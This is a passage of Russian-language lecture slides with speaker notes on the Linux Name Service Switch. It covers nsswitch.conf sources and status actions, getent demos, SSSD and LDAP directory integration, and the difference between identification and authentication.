список источников, между которыми могут стоять действия в квадратных скобках. Справа –
файл чистой Ubuntu Server 26.04 (комментарии опущены): учётные базы passwd/group/shadow
читаются прежде всего из файлов – ровно та картина, которую мы строили в разделах 2–3;
второй источник, systemd (пакет libnss-systemd), добавляет записи, которые ведёт сам systemd, –
например динамических пользователей служб (DynamicUser=); hosts объединяет файл и DNS. Источник db – это
предсобранные makedb-базы (/var/lib/misc), ускоряющие поиск в больших services/protocols;
netgroup: nis – исторический след NIS. Существенно, что файл один на систему и действует
на каждый процесс. И деталь, важная для администрирования: с glibc 2.33 файл
перечитывается автоматически – правка вступает в силу без перезапуска служб (но кеши
самих источников никто не сбрасывает – раздел 6.5).
-->

---

# Базы данных NSS и типовые источники

<div class="grid grid-cols-2 gap-4 items-start mt-1">
<div>

**Базы данных** (что спрашивают):

<div class="t-table text-xs mt-1">

| База | Содержимое · интерфейс |
|---|---|
| `passwd` | учётные записи · <Man p="getpwnam(3)" /> |
| `group` | группы и список членов · <Man p="getgrnam(3)" /> |
| `shadow` | теневые записи · <Man p="getspnam(3)" /> |
| `initgroups` | вторичные группы · <Man p="getgrouplist(3)" /> |
| `hosts` | имена узлов · <Man p="getaddrinfo(3)" /> |
| `services` | службы и порты · <Man p="getservbyname(3)" /> |
| `netgroup` | сетевые группы · <Man p="innetgr(3)" /> |

</div>

</div>
<div>

**Источники** (кто отвечает):

<div class="t-table text-xs mt-1">

| Источник | Назначение |
|---|---|
| `files` | классические локальные файлы |
| `dns` | резолвер DNS из libc (<Man p="resolv.conf(5)" />) |
| `resolve` | служба systemd-resolved |
| `systemd` | учётные записи systemd: динамические пользователи служб |
| `sss` | SSSD: LDAP, AD, FreeIPA (раздел 6.4) |
| `winbind` | Samba, домены Windows |
| `myhostname` | имя локального узла, `localhost` |
| `compat` | `files` + NIS-совместимый синтаксис `+/-` |
| `db` | предсобранные базы <Man p="makedb(1)" href="https://manpages.ubuntu.com/manpages/noble/man1/makedb.1.html" /> |

</div>

</div>
</div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
Не каждый источник обслуживает каждую базу: например, <code>dns</code> отвечает только за
<code>hosts</code>. Источник
доступен, лишь когда его модуль установлен – строка в конфигурации сама по себе
ничего не загружает.
</div>

<Refs ids="man-nsswitch glibc-manual-nss nss-resolve sssd-docs" />

<!--
Словарь конфигурации с двух сторон. Слева – базы данных: все знакомые по разделу 5
интерфейсы на месте (passwd/group/shadow), плюс initgroups – отдельная база для
вычисления вторичных групп при входе (именно её использует getgrouplist, и её политика
может отличаться от group!), hosts/services/netgroup – сетевой мир. Справа – источники:
files и dns очевидны; resolve – адаптер к systemd-resolved (на Ubuntu resolved по
умолчанию подключён иначе – через заглушку 127.0.0.53 в resolv.conf, так что строки
resolve в умолчаниях нет); sss и winbind – мосты к каталогам; myhostname гарантирует
разрешение собственного имени узла; compat сохраняет синтаксис +@группа эпохи NIS.
Две оговорки внизу важны на практике: пары «база-источник» поддерживаются не все, и
модуль должен быть установлен – опечатка или отсутствующий пакет превращают источник
в молчаливо пропускаемый (статус UNAVAIL – следующий слайд).
-->

---

# Поиск – конечный автомат: статус ответа определяет порядок обхода источников

<div>

Опрос источников – не простой перебор: каждый источник возвращает **код состояния**,
и для каждого кода определено **действие по умолчанию**.

</div>

<div class="grid grid-cols-[1.15fr_1fr] gap-4 items-start mt-2">
<div>

<div class="t-table text-xs">

| Код состояния | Смысл | По умолчанию |
|---|---|---|
| `SUCCESS` | запись найдена | **return** – вернуть ответ |
| `NOTFOUND` | источник работает, записи **нет** | continue – следующий источник |
| `UNAVAIL` | источник **недоступен** или не поддерживает базу | continue |
| `TRYAGAIN` | временный сбой (занято, нет ресурсов) | continue |

</div>

</div>
<div>

<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>NOTFOUND ≠ UNAVAIL.</b> «Записи нет» – <b>авторитетный отрицательный ответ</b>
работающего источника; «источник недоступен» – отсутствие ответа. Действие по умолчанию
в обоих случаях одинаковое (продолжить поиск), однако с точки зрения безопасности различие 
между статусами имеет ключевое значение (раздел 6.6).
</div>

</div>
</div>

Проход `hosts: files dns` для имени, которого нет в `/etc/hosts`:

<BlockFlow size="0.8rem" class="mt-2" :blocks="[
  { head: 'getaddrinfo()', sub: 'запрос имени' },
  { head: 'files', mono: true, sub: '/etc/hosts:\nNOTFOUND', fill: 'dark' },
  { head: 'dns', mono: true, sub: 'серверы DNS:\nSUCCESS', fill: 'dark' },
  { head: 'ответ приложению', sub: 'адреса узла', fill: 'green' },
]" :arrows="['база hosts', 'continue', 'return']" />

<Refs ids="man-nsswitch glibc-manual-nss" />

<!--
Ядро семантики NSS. Источник отвечает одним из четырёх кодов, и по коду диспетчер
решает: вернуть результат или спросить следующего. Умолчания естественны: нашли –
отдаём (SUCCESS=return), во всех остальных случаях пробуем дальше. Схема внизу
прослеживает типовой путь: имени нет в /etc/hosts – files честно отвечает NOTFOUND,
поиск продолжается в DNS, там SUCCESS – и ответ уходит приложению; если бы и DNS
ответил NOTFOUND, приложение получило бы ошибку (для getaddrinfo – EAI_NONAME).
Акцент слайда – различие NOTFOUND и UNAVAIL: первое – «я работаю, и такой записи нет»,
второе – «я не смог ответить» (нет модуля, не открылся файл, недоступен демон).
Умолчания оба случая гонят дальше по списку, но хорошая политика должна их различать:
авторитетное «нет» и отказ инфраструктуры – разные события и с точки зрения
корректности, и с точки зрения безопасности. Инструменты управления – действия –
на следующем слайде, а сначала посмотрим на умолчания в деле.
-->

---

# Демо 12: три сценария поиска имени узла

Утилита <Man p="getent(1)" /> позволяет выполнять запросы к базе NSS согласно настроенным в 
`/etc/nsswitch.conf` правилам – аналогично приложениям, вызывающим функции libc
(`getent hosts` = <Man p="gethostbyname(3)" />, `getent ahosts` = <Man p="getaddrinfo(3)" />); ключ `-s` ограничивает поиск одним источником.

<div class="grid grid-cols-2 gap-4 mt-2 items-start">
<div>

<TerminalCapture src="captures/12-nss-hosts.txt" section="Имя есть в /etc/hosts" title="demo 12 · имя в /etc/hosts" fontSize="0.5rem">
  <TCallout :line="6" :col="1" :span="37" :n="1" />
</TerminalCapture>

<TerminalCapture src="captures/12-nss-hosts.txt" section="Имя только в DNS" title="demo 12 · имя только в DNS" fontSize="0.5rem">
  <TCallout :line="1" :col="10" :span="8" :n="2" badge="br" />
  <TCallout :line="2" :col="1" :span="1" :n="2" />
  <TCallout :line="5" :col="1" :span="22" :n="3" />
</TerminalCapture>

<TerminalCapture class="mt-3" src="captures/12-nss-hosts.txt" section="Имени нет нигде" title="demo 12 · имени нет нигде" fontSize="0.5rem">
  <TCallout :line="2" :col="1" :span="1" :n="4" />
</TerminalCapture>

</div>
<div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1">
<div><span class="co-ball">1</span> <code>files</code> нашёл запись – DNS не опрашивался</div>
<div><span class="co-ball">2</span> только <code>files</code>: NOTFOUND, код выхода 2</div>
<div><span class="co-ball">3</span> полный проход: ответ пришёл из DNS</div>
<div><span class="co-ball">4</span> NOTFOUND в обоих источниках – ошибка поиска</div>
</div>
</div>

</div>
</div>

<SrcRef>
См. <code>demos/12-nss-hosts.sh</code>. Политика – умолчание Ubuntu: <code>hosts: files dns</code>.
</SrcRef>

<!--
Три исхода на живой системе; инструмент – getent, который делает ровно те же вызовы
libc, что приложения, и потому честно показывает картину NSS (в отличие от dig,
говорящего с DNS напрямую мимо NSS, – расхождение их ответов само по себе диагностично).
Сценарий 1: имя intranet.example.test добавлено в /etc/hosts – files отвечает SUCCESS,
действие по умолчанию return, DNS не трогаем; адрес 192.0.2.80 – документационный
(TEST-NET-1). Сценарий 2: google.com в локальном файле нет – getent -s files
подтверждает NOTFOUND (код выхода 2), а полный проход возвращает адреса из DNS: сработал
continue. Сценарий 3: вымышленное имя – оба источника NOTFOUND, приложение получает
отказ. Четвёртый исход – источник недоступен – на следующем слайде.
-->

---

# Демо 12: источник недоступен – поиск продолжается

<div class="grid grid-cols-[1.25fr_1fr] gap-4 mt-1 items-start">
<div>

<TerminalCapture src="captures/12-nss-hosts.txt" section="Файловый источник недоступен" title="demo 12 · files → UNAVAIL" fontSize="0.47rem">
  <TCallout :line="1" :col="3" :span="20" :n="1" />
  <TCallout :line="4" :col="1" :span="1" :n="2" />
  <TCallout :line="6" :col="1" :span="37" :n="3" />
  <TCallout :line="7" :col="10" :span="6" :n="4" />
  <TCallout :line="11" :col="54" :span="9" :n="5" />
  <TCallout :line="15" :col="12" :span="10" :n="6" />
</TerminalCapture>

</div>
<div>

<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1">
<div><span class="co-ball">1</span> файл сделан нечитаемым – для непривилегированного процесса источник <b>недоступен</b></div>
<div><span class="co-ball">2</span> один лишь источник <code>files</code> ответить не может (UNAVAIL)</div>
<div><span class="co-ball">3</span> полный поиск имя <b>находит</b>: UNAVAIL → continue → следующий источник</div>
<div><span class="co-ball">4</span> ответ дал источник <code>dns</code>…</div>
<div><span class="co-ball">5</span> <code>strace</code> показывает причину отказа <code>files</code>: <code>open("/etc/hosts") = EACCES</code></div>
<div><span class="co-ball">6</span> …потому что DNS-резолвер сервера – <code>systemd-resolved</code>, а он сам читает <code>/etc/hosts</code></div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Вывод:</b> отказ источника по умолчанию <b>не фатален</b> – поиск «проваливается»
дальше по списку (fail-open). Полезно для живучести системы; подходит ли с точки зрения 
безопасности – вопрос политики (раздел 6.6).
</div>

</v-click>

</div>
</div>

<SrcRef>
См. <code>demos/12-nss-hosts.sh</code> (сеанс пользователя <code>bob</code>; <code>$</code> – его приглашение).
</SrcRef>

<!--
Четвёртый исход: источник не отвечает вовсе. Воспроизводим честный UNAVAIL: лишаем
/etc/hosts прав на чтение; для root файл всё равно открылся бы (CAP_DAC_OVERRIDE),
поэтому запросы выполняет непривилегированный bob. Модуль files не может
открыть файл – это не «записи нет», а «не смог ответить»: UNAVAIL. Поведение по
умолчанию – continue: поиск переходит к источнику dns. На установленном сервере Ubuntu
резолвер из resolv.conf – это локальная служба systemd-resolved (127.0.0.53), которая сама
читает /etc/hosts и потому отвечает и на локальное имя intranet: система «пережила» отказ
источника незаметно для приложения. (Без systemd-resolved – например, в контейнере – локальное
имя в этот момент потерялось бы, а публичные продолжали бы находиться.)
strace документирует первопричину: EACCES на openat. Этот сценарий – модель любого
отказа источника: сломанный модуль, упавший демон SSSD, недоступный сервер каталога.
По умолчанию NSS ведёт себя fail-open – продолжает искать в оставшихся источниках;
менять это умолчание или нет – решают действия, наша следующая тема.
-->

---

# `[СТАТУС=действие]` переопределяет умолчания

<div>

Для каждого источника можно переопределить **действие** – реакцию на код состояния проверки. 
Действия записываются **справа** от названия источника:

</div>

<div class="p-2 bg-gray-100 rounded text-sm font-mono mt-1">
[СТАТУС=действие] &nbsp;·&nbsp; [!СТАТУС=действие] &nbsp;(<b>!</b> – «любой статус, кроме…»)
</div>

<div class="t-table text-xs mt-2">

| Действие | Эффект |
|---|---|
| `return` | завершить поиск: вернуть результат или «не найдено» |
| `continue` | перейти к следующему источнику |
| `merge` | только `group`, glibc ≥ 2.24: объединить списки членов одноимённых групп (демо 13) |

</div>

<div class="text-sm mt-2">

- `hosts: files [NOTFOUND=return] dns` – локальный файл **авторитетен**: имени нет в `/etc/hosts` → DNS не спрашивается;
- `hosts: resolve [!UNAVAIL=return] dns` – ответ `systemd-resolved` окончателен (и «найдено», и «не найдено»); `dns` – только при недоступности службы (`files` можно не указывать: `systemd-resolved` учитывает `/etc/hosts`);
- `group: files [SUCCESS=merge] sss` – найденная группа **дополняется** членами одноимённой группы каталога.

</div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
Политика определяется для всей базы целиком: обязательно продумывать её полностью – для <b>всех</b> статусов, а не
только для «нашлось/не нашлось», см. демо 13.
</div>

<Refs ids="man-nsswitch glibc-manual-nss nss-resolve" />

<!--
Язык тонкой настройки. Синтаксис: в квадратных скобках статус (или его отрицание
через !), знак равенства, действие. Действий три: return, continue и специализированное
merge для группы (появилось в glibc 2.24; работает только для точечного поиска группы,
не для перебора getgrent, и дубликаты членов не устраняет). Разбор примеров: первый
делает локальный файл авторитетным – это сознательный отказ от DNS для имён, которых
нет в hosts: подходит изолированным стендам, но неуместен в общем случае. Второй –
упрощённая строка из документации systemd: resolve объявляется главным (его NOTFOUND тоже
окончателен – «!UNAVAIL=return» значит «вернись при любом статусе, кроме недоступности»),
а падение службы не парализует систему. Резонный вопрос: почему files не первым, «как
обычно»? Потому что systemd-resolved сам читает /etc/hosts (и кеширует его записи) –
локальные имена не теряются, а один источник единообразно обслуживает файл, DNS и
LLMNR/mDNS; ставить resolve перед files рекомендует man-страница nss-resolve(8);
в рекомендуемой там строке files стоит после resolve – как аварийный резерв. Третий – содержательное объединение групп из
двух источников. Существенно: действие относится к предыдущему источнику. И главное
правило проектирования политик – думать обо всех четырёх статусах; чем это кончается,
когда думают только об «available/unavailable», покажет демо 13.
-->

---

# Демо 13: одна база – два источника

Для демонстраций развёрнут каталог LDAP с пользователем `dave` и подключён SSSD
(подробнее в разделе 6.4); локальный пользователь `bob` – из `/etc/passwd`.

<div class="grid grid-cols-[1.2fr_1fr] gap-4 mt-2 items-start">
<div>

<TerminalCapture src="captures/13-nss-sssd.txt" section="Файлы или каталог" title="demo 13 · passwd: files systemd sss" fontSize="0.5rem">
  <TCallout :line="2" :col="17" :span="17" :n="1" />
  <TCallout :line="6" :col="1" :span="1" :n="2" />
  <TCallout :line="8" :col="1" :span="1" :n="2" />
  <TCallout :line="13" :col="1" :span="52" :n="3" />
  <TCallout :line="14" :col="10" :span="8" :n="4" />
  <TCallout :line="15" :col="1" :span="1" :n="4" />
  <TCallout :line="20" :col="31" :span="34" :n="5" />
</TerminalCapture>

</div>
<div>

<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1">
<div><span class="co-ball">1</span> политика: сначала локальные источники (<code>files</code>, <code>systemd</code>), затем <code>sss</code></div>
<div><span class="co-ball">2</span> в локальных файлах нет ни пользователя <code>dave</code>, ни групп <code>dave</code> и <code>developers</code></div>
<div><span class="co-ball">3</span> <code>getpwnam</code> его находит – запись пришла из LDAP (<code>*</code> в поле пароля: хеш здесь не хранится)</div>
<div><span class="co-ball">4</span> <code>-s files</code> – NOTFOUND: подтверждение, что информация пришла не из файлов…</div>
<div><span class="co-ball">5</span> …и вторичные группы (<code>initgroups</code>) собраны из каталога</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Вывод:</b> приложения (и <code>getent</code>, и <code>id</code>, и <code>login</code>) не отличают локального
пользователя от каталожного – NSS работает, как заявлено.
</div>

</v-click>

</div>
</div>

<SrcRef>
См. <code>demos/13-nss-sssd.sh</code>; политика – <code>passwd: files systemd sss</code>.
</SrcRef>

<!--
Первая демонстрация связки с каталогом – пока как с «чёрным ящиком»: есть LDAP-сервер
с записью dave (UID 5000) и локальный bob (UID 1001). Сначала фиксируем политику –
grep по nsswitch.conf: passwd и group читаются как files systemd sss. Затем grep по локальным
файлам подтверждает исходное состояние: в /etc/passwd нет пользователя dave, в
/etc/group – ни группы dave, ни developers (это пригодится в п. 5: всё членство dave
придёт из каталога). getent passwd dave тем не
менее возвращает полноценную запись – все семь полей на месте, но в поле пароля «*»:
источник отдаёт только идентификационные данные, хеш пароля через NSS не раздаётся
(к этой границе вернёмся в разделе 6.4). Изоляция источников ключом -s доказывает
маршрут: files – NOTFOUND, sss – SUCCESS. Наконец id dave показывает и вторичные
группы из каталога – работает база initgroups. Польза для администратора: getent -s –
первый инструмент диагностики «кто мне это ответил».
-->

---

# Демо 13: подвох действия `[!UNAVAIL=return]` – NOTFOUND тоже прерывает поиск

Замысел политики: «спрашивать LDAP, файлы – только если SSSD недоступен», результат – иной.

<div class="grid grid-cols-[1.2fr_1fr] gap-4 mt-2 items-start">
<div>

<TerminalCapture src="captures/13-nss-sssd.txt" section="Ловушка" title="demo 13 · passwd: sss [!UNAVAIL=return] files" fontSize="0.5rem">
  <TCallout :line="2" :col="17" :span="27" :n="1" />
  <TCallout :line="7" :col="1" :span="1" :n="2" />
  <TCallout :line="9" :col="1" :span="1" :n="3" />
  <TCallout :line="13" :col="1" :span="31" :n="4" />
</TerminalCapture>

</div>
<div>

<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1">
<div><span class="co-ball">1</span> LDAP (с помощью SSSD) – первым; <code>files</code> – «резерв»</div>
<div><span class="co-ball">2</span> SSSD работает и отвечает про <code>root</code> NOTFOUND → <b>return</b>: до файлов поиск не дошёл – <code>root</code> «исчез»</div>
<div><span class="co-ball">3</span> исчезли <b>все</b> локальные записи (<code>bob</code>)</div>
<div><span class="co-ball">4</span> SSSD остановлен (UNAVAIL) – и только теперь файлы снова используются</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Вывод:</b> «кроме UNAVAIL» включает и NOTFOUND – авторитетное «нет» от SSSD
завершает поиск, и локальные записи видны, <b>только пока сервис недоступен</b>. Правильный
порядок – <code>files systemd sss</code>: локальные записи (включая <code>root</code>) разрешаются всегда и без сети.
</div>

</v-click>

</div>
</div>

<SrcRef>
См. <code>demos/13-nss-sssd.sh</code>.
</SrcRef>

<!--
Поучительная ошибка конфигурирования. Замысел звучит разумно: «основной источник –
каталог, файлы – аварийный резерв». Но [!UNAVAIL=return] возвращает управление при
ЛЮБОМ статусе, кроме недоступности, – в том числе при NOTFOUND. Каталог предприятия
про root, bob и прочие локальные записи честно отвечает «не найдено» – и это «не
найдено» становится окончательным ответом всей системы: пока SSSD жив, локальных
пользователей не существует. Демонстрация доводит до парадокса: останавливаем SSSD –
sss возвращает UNAVAIL, запрет не срабатывает, и root «воскресает». Такая политика
ломает аварийный вход (root должен разрешаться без сети!) и усложняет диагностику.
Мораль дублирует предыдущие слайды: проектируя действия, перебирайте все статусы.
Для учётных баз каноничен порядок files sss – локальное первым; а когда действительно
нужно расширить ответы каталогом, есть осмысленный инструмент – merge, следующий слайд.
-->

---

# Демо 13: `[SUCCESS=merge]` объединяет членов группы

Группа `developers` (GID 5100) существует **в обоих источниках**: локально – с членом
`bob`, в каталоге – с членом `dave`:

<div class="grid grid-cols-[1.25fr_1fr] gap-4 mt-2 items-start">
<div>

<TerminalCapture src="captures/13-nss-sssd.txt" section="Объединение групп" title="demo 13 · group: files [SUCCESS=merge] sss systemd" fontSize="0.47rem">
  <TCallout :line="2" :col="19" :span="3" :n="1" />
  <TCallout :line="5" :col="12" :span="4" :n="2" />
  <TCallout :line="10" :col="19" :span="3" :n="3" />
  <TCallout :line="12" :col="31" :span="33" :n="4" />
  <TCallout :line="14" :col="19" :span="8" :n="5" />
</TerminalCapture>

</div>
<div>

<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1">
<div><span class="co-ball">1</span> локальный список членов: <code>bob</code></div>
<div><span class="co-ball">2</span> каталожный список: <code>dave</code></div>
<div><span class="co-ball">3</span> по стандартной политике: <code>files</code> ответил SUCCESS → return, <code>dave</code> потерян</div>
<div><span class="co-ball">4</span> включаем <code>merge</code>…</div>
<div><span class="co-ball">5</span> …и списки объединены</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Осмысленное применение действий</b> для учётных данных: локальные и
централизованные членства складываются, а не вытесняют друг друга. Родственный
приём – <code>initgroups: files [SUCCESS=continue] sss</code>: вторичные группы
пользователя собираются из обоих источников.
</div>

</v-click>

</div>
</div>

<SrcRef>
См. <code>demos/13-nss-sssd.sh</code>. Требование <code>merge</code>: одинаковые имя и GID записи в обоих источниках.
</SrcRef>

<!--
Полезный, а не поучительный пример действий. Сюжет типичен для гибридной инфраструктуры:
группе developers нужны и локальный технологический пользователь bob, и каталожный dave.
С умолчаниями получить обоих нельзя: files находит группу первым, SUCCESS=return – и
каталожные члены отброшены (п. 3); поменять источники местами – потеряются локальные.
merge решает именно эту задачу: при SUCCESS поиск продолжается, и список членов
одноимённой группы следующего источника приклеивается к ответу. Обратите внимание на
порядок в строке: merge связывает два соседних источника, поэтому sss поставлен сразу
после files, а systemd перенесён в конец – в варианте files [SUCCESS=merge] systemd sss
на том же сервере члены группы не объединяются. Ограничения дисциплины
ради: имя и GID должны совпадать (иначе это разные группы – и правильно, что не
сливаются), дубликаты членов не устраняются, на перебор getgrent действие не
распространяется. Родственный паттерн из документации SSSD – initgroups:
files [SUCCESS=continue] sss – тем же способом собирает вторичные группы пользователя
из двух миров. Вот ответ на вопрос «зачем действия администратору учётных записей»:
не экзотика, а штатный инструмент гибридных сред.
-->

---
layout: section
---

# 6. Name Service Switch

<SectionTOC prefix="6" :current="4" :items="[
  'От локальных файлов к централизованной базе',
  'Архитектура NSS',
  'Конфигурация: nsswitch.conf',
  'SSSD и службы каталогов',
  'Производительность и кеширование',
  'Безопасность NSS',
]" />

---

# Централизованные службы каталогов: LDAP, Active Directory, FreeIPA

<div class="grid grid-cols-[1.25fr_1fr] gap-4 items-start">
<div>

<div class="t-table text-xs mt-1">

| Название | О системе |
|---|---|
| **LDAP** | Открытый протокол доступа к каталогам (<Rfc n="4511" />) и класс серверов (OpenLDAP, 389 DS). Каталог – дерево записей с атрибутами; классы `posixAccount` и `posixGroup` (<Rfc n="2307" />) хранят поля `passwd` и `group`. |
| **Active Directory** | Каталог Microsoft: LDAP + Kerberos + собственные расширения; фактический стандарт корпоративных сетей Windows. |
| **FreeIPA** | Открытый аналог для Linux-сред: 389 Directory Server + MIT Kerberos + DNS + центр сертификации, единое управление. |

</div>

<div class="p-2 border-l-4 border-sky-500 bg-sky-500/10 text-xs mt-2">
Запись каталога – та же строка <code>passwd</code>, разложенная по атрибутам:
<code>uidNumber</code> ↔ UID, <code>gidNumber</code> ↔ GID,
<code>homeDirectory</code>, <code>loginShell</code> – см. пример справа.
</div>

</div>
<div>

<TerminalCapture src="captures/13-nss-sssd.txt" section="Каталог LDAP" title="demo 13 · запись posixAccount" fontSize="0.47rem">
  <TCallout :line="7" :col="14" :span="12" :n="1" />
  <TCallout :line="12" :col="1" :span="15" :n="2" :rows="2" />
  <TCallout :line="14" :col="1" :span="25" :n="3" :rows="2" />
</TerminalCapture>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<div class="space-y-1">
<div><span class="co-ball">1</span> класс POSIX-учётной записи (<Rfc n="2307" />)</div>
<div><span class="co-ball">2</span> атрибуты UID и GID – поля 3–4 <code>passwd</code></div>
<div><span class="co-ball">3</span> домашняя директория и оболочка – поля 6–7</div>
</div>
</div>

</div>
</div>

<Refs ids="rfc4511 rfc2307 ms-adds freeipa" />

<!--
Знакомство с «другой стороной» sss. LDAP – и протокол (RFC 4511), и семейство серверов;
данные организованы деревом записей с атрибутами, а схема RFC 2307 отображает в них
знакомые поля passwd/group: uidNumber, gidNumber, homeDirectory, loginShell, memberUid.
В транскрипте – запись dave из лабораторного OpenLDAP (команда ldapsearch): это ровно
тот источник, из которого getent доставал запись на предыдущих слайдах. Active
Directory – тот же LDAP-каталог в основе, плюс Kerberos для аутентификации и
расширения Microsoft; в организациях со смешанной инфраструктурой Linux-машины часто
подключаются именно к AD. FreeIPA – открытая интеграционная сборка той же идеи для
Linux: 389 DS, MIT Kerberos, DNS и CA под единой консолью. Для NSS различия между
ними скрыты: со стороны nsswitch.conf всё это – источник sss.
-->

---

# SSSD – посредник между NSS и каталогом

<div>

**SSSD** (System Security Services Daemon) – системный демон, реализующий взаимодействие 
с LDAP, Active Directory и другими провайдерами идентифицирующей информации. Модуль 
`libnss_sss` диспетчеризует запросы от прикладных программ SSSD, который выполняет запрос
к провайдеру, возвращает ответы и **кеширует** их (для работы в режиме offline).

</div>

<div class="sssd-flow mt-2">
  <div class="bf-block bf-fill-tint"><div class="bf-head">приложение</div><div class="bf-sub">getpwnam("dave")</div></div>
  <div class="sf-h"></div>
  <div class="bf-block bf-fill-dark"><div class="bf-head">glibc · NSS</div><div class="bf-sub">passwd: files systemd sss</div></div>
  <div class="sf-h"></div>
  <div class="bf-block bf-fill-tint"><div class="bf-head bf-mono">libnss_sss</div><div class="bf-sub">UNIX-сокет</div></div>
  <div class="sf-h"></div>
  <div class="bf-block bf-fill-accent"><div class="bf-head">демон SSSD</div><div class="bf-sub">кеш · офлайн-режим · sssd.conf</div></div>
  <div class="sf-h"></div>
  <div class="bf-block bf-fill-tint"><div class="bf-head">служба каталогов</div><div class="bf-sub">LDAP · AD · FreeIPA</div></div>
</div>

<div class="grid grid-cols-[1fr_1.1fr] gap-4 mt-3 items-start">
<div>

- один демон обслуживает **все** процессы машины – служба каталогов не атакуется тысячей прямых подключений;
- поставщики данных (`id_provider`): `ldap`, `ad`, `ipa`, `proxy`;
- пакет `libnss-sss` (зависимость `sssd`) при установке **сам дописывает** `sss` в `nsswitch.conf`.

</div>
<div>

<TerminalCapture src="captures/13-nss-sssd.txt" section="Подключение sss" title="demo 13 · sssd.conf и nsswitch.conf" fontSize="0.4rem">
  <TCallout :line="5" :col="12" :span="8" :n="1" />
  <TCallout :line="8" :col="1" :span="18" :n="2" />
  <TCallout :line="20" :col="17" :span="17" :n="3" :rows="3" />
</TerminalCapture>

</div>
</div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<span class="co-ball">1</span> два клиентских сервиса: <code>nss</code> и <code>pam</code> ·
<span class="co-ball">2</span> поставщик – LDAP ·
<span class="co-ball">3</span> учётные базы: локальные источники, затем служба каталогов
</div>

<Refs ids="sssd-docs man-nsswitch" />

<style>
/* Горизонтальная схема «приложение → … → каталог» в стиле BlockFlow; стили слайда-схемы 6.2 здесь недоступны – блок стилей в Slidev послайдовый. */
.sssd-flow { display: flex; align-items: stretch; font-size: 0.72rem; text-align: center; }
.sssd-flow .bf-block { flex: 1 1 0; }
.sssd-flow .sf-h { flex: 0 0 1.5em; position: relative; height: 2px; background: #555; align-self: center; }
.sssd-flow .sf-h::after { content: ''; position: absolute; right: -4px; top: -3px; border: 4px solid transparent; border-left-color: #555; }
</style>

<!--
Почему между NSS и каталогом нужен демон, а не «просто модуль libnss_ldap» (такой
исторически был)? Три причины. Первая – соединения: модуль работает внутри каждого
процесса, и без посредника каждый ls держал бы собственную LDAP-сессию; SSSD
мультиплексирует запросы всех процессов через локальный UNIX-сокет. Вторая – кеш и
офлайн-режим: ноутбук без сети продолжает узнавать своего пользователя. Третья –
единая точка конфигурации и безопасности: TLS, Kerberos, выбор поставщика (ldap/ad/ipa)
настраиваются в одном sssd.conf, закрытом от посторонних (в Ubuntu 26.04 служба работает от пользователя sssd; файл – 640 root:sssd). В транскрипте – лабораторная
конфигурация демо 13: поставщик ldap, база поиска dc=example,dc=test; выделенные строки
nsswitch.conf пакет libnss-sss (зависимость sssd) добавил при установке сам. Честная оговорка: в лаборатории
канал к slapd без TLS (ldap_id_use_start_tls = false) – в эксплуатации так нельзя,
о чём говорит и имя второй опции (…never_use_in_production).
-->

---

# Получение сведений – не аутентификация

<div>

NSS отвечает на вопрос **«кто такой `dave`?»** (UID, группы, домашняя директория, оболочка) – 
решается задача **идентификации** (раздел 1). Проверку подлинности – **аутентификацию** – NSS
не выполняет: поле пароля из `sss` приходит равным `*`, хеши не передаются.

</div>

<div class="p-2 border-l-4 border-sky-500 bg-sky-500/10 text-xs">
<b>Разделение в SSSD:</b> сервис <code>nss</code> выдаёт идентификационные данные
(этот раздел), сервис <code>pam</code> проверяет аутентификаторы по каталогу или
Kerberos – с ним работает подсистема <b>PAM</b>, предмет лекции 3.
</div>

<div class="p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs mt-3">
<b>Итог раздела 6.4:</b> служба каталогов хранит записи; SSSD доставляет и кеширует; NSS
отдаёт их приложениям через неизменный интерфейс; аутентификацию выполняет PAM.
</div>

<Refs ids="gost-58833 sssd-docs glibc-manual-nss" />

<!--
Критически важная граница – возвращаемся к паре определений ГОСТ Р 58833-2020 из
раздела 1. Всё, что делал NSS в этом разделе, – идентификация: сопоставление имени
записи и её атрибутов. Подлинность никто не проверял: getent passwd dave работает без
пароля, и в поле пароля – «*». Проверка аутентификаторов идёт другим путём: PAM →
ответчик pam SSSD → LDAP bind или Kerberos; даже внутри одного демона эти пути
логически разделены. Мост к
лекции 3 переброшен: там та же модульность, что NSS дал идентификации, появится у
аутентификации – PAM.
-->

---
layout: section
---

# 6. Name Service Switch

<SectionTOC prefix="6" :current="5" :items="[
  'От локальных файлов к централизованной базе',
  'Архитектура NSS',
  'Конфигурация: nsswitch.conf',
  'SSSD и службы каталогов',
  'Производительность и кеширование',
  'Безопасность NSS',
]" />

---

# Влияние NSS на производительность

<div>

Наибольший вклад в время работы функций-запросов libc вносит **источник** (провайдер), 
сам диспетчер дёшев: выполняемые им операции сводятся к разбору файлов конфигурации и 
вызову функции модуля.

</div>

<div class="grid grid-cols-2 gap-4 mt-2 items-start">
<div>

**Что определяет задержку:**

- **порядок источников**: медленный источник в начале списка задерживает каждый запрос, «проваливающийся» дальше;
- **отрицательные поиски**: запрос несуществующего имени проходит **весь** список – худший случай повторяется чаще, чем кажется;
